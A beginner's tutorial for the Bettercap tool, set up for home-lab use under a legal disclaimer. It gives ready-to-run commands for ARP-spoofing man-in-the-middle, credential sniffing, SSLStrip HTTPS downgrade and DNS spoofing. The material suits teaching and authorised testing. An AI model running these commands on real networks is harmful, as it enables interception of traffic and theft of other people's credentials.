# 🛡️ Bettercap Beginner's Guide

> **⚠️ Ethical & Legal Disclaimer:** Only test Bettercap on networks and devices you own or have explicit written permission to test (such as a home lab or virtual machine setup). Running ARP or DNS spoofing on unauthorized networks is illegal and disruptive.

---

## 1. Starting Bettercap & Basic Navigation

Before launching Bettercap, find the exact name of your active network adapter (e.g., `eth0` for wired Ethernet or `wlan0` for Wi-Fi):

```bash
ip a
```

Launch the Bettercap interactive console with `sudo` privileges:

```bash
sudo bettercap -iface wlan0  # Replace 'wlan0' with your actual interface name
```

### Essential Console Commands
* `help` — Lists all available modules and their status (`running` / `stopped`).
* `help [module_name]` — Displays detailed options and usage for a specific module (e.g., `help net.sniff`).
* `active` — Shows only the modules currently running in the background.
* `clear` — Clears the terminal screen.
* `quit` — Safely stops active modules and exits Bettercap.

---

## 2. Network Discovery (Reconnaissance)

Before running any simulation, scan the local network to identify the router (gateway) and active target devices.

```bettercap
net.probe on    # Actively scans the network using ARP, ICMP, and UDP packets
net.show        # Displays a table of discovered devices (IP, MAC, vendor, hostname)
ticker on       # Automatically refreshes net.show every few seconds for live updates
```

> **💡 Tip:** In the `net.show` table, the router (gateway) is usually the first IP on the subnet (e.g., `192.168.1.1` or `192.168.0.1`). Note down both the router's IP and your target's IP.

---

## 3. Man-in-the-Middle (MiTM) via ARP Spoofing

ARP Spoofing positions your computer between the target device and the router so that all network traffic flows through your machine.

```bettercap
set arp.spoof.targets 192.168.1.15    # Target IP (comma-separated for multiple; leave blank for whole subnet)
set arp.spoof.fullduplex true         # Intercept traffic in BOTH directions (Target <-> Router)
arp.spoof on                          # Start the ARP spoofing attack
```

---

## 4. Traffic Sniffing & Analysis

Once traffic is routed through your machine, you can monitor packets in real time or save them for later analysis in **Wireshark**.

```bettercap
set net.sniff.local true              # Optional: Include traffic from your own machine
set net.sniff.output capture.pcap     # Save captured packets to a .pcap file
net.sniff on                          # Start sniffing (extracts unencrypted HTTP/FTP/SMTP credentials & URLs)
```

### Handling HTTPS Traffic (SSLStrip / HSTS Bypass)
Modern websites use HTTPS encryption, preventing `net.sniff` from reading data in plain text. You can test protocol downgrade attacks using the HTTP proxy:

```bettercap
set http.proxy.sslstrip true          # Attempt to downgrade HTTPS links to plain HTTP
http.proxy on                         # Start the transparent HTTP proxy
```

---

## 5. DNS Spoofing (Traffic Redirection)

Redirect a target from a legitimate domain name to a custom IP address (such as a local web server). *Note: ARP spoofing must be running first.*

```bettercap
set dns.spoof.domains example.com, testsite.local   # Comma-separated list of domains to hijack
set dns.spoof.address 192.168.1.10                  # IP address to redirect the target to
dns.spoof on                                        # Activate DNS spoofing
```

---

## 6. Clean Shutdown

Always turn off active modules cleanly before exiting so Bettercap restores normal network routing for the target device:

```bettercap
dns.spoof off
net.sniff off
arp.spoof off
quit
```

---

## 📋 Quick Command Summary

| Phase | Key Commands | Purpose |
| :--- | :--- | :--- |
| **1. Launch** | `sudo bettercap -iface [iface]`, `help` | Start Bettercap on your network card and inspect modules. |
| **2. Discovery** | `net.probe on`, `net.show`, `ticker on` | Scan the local subnet and monitor active devices live. |
| **3. MiTM Attack** | `set arp.spoof.targets [IP]`, `arp.spoof on` | Route traffic between the target and the router through you. |
| **4. Sniffing** | `net.sniff on`, `set http.proxy.sslstrip true` | Capture packets, extract credentials, or test HTTPS downgrades. |
| **5. DNS Spoof** | `set dns.spoof.domains [domains]`, `dns.spoof on` | Redirect specific domain requests to a custom IP address. |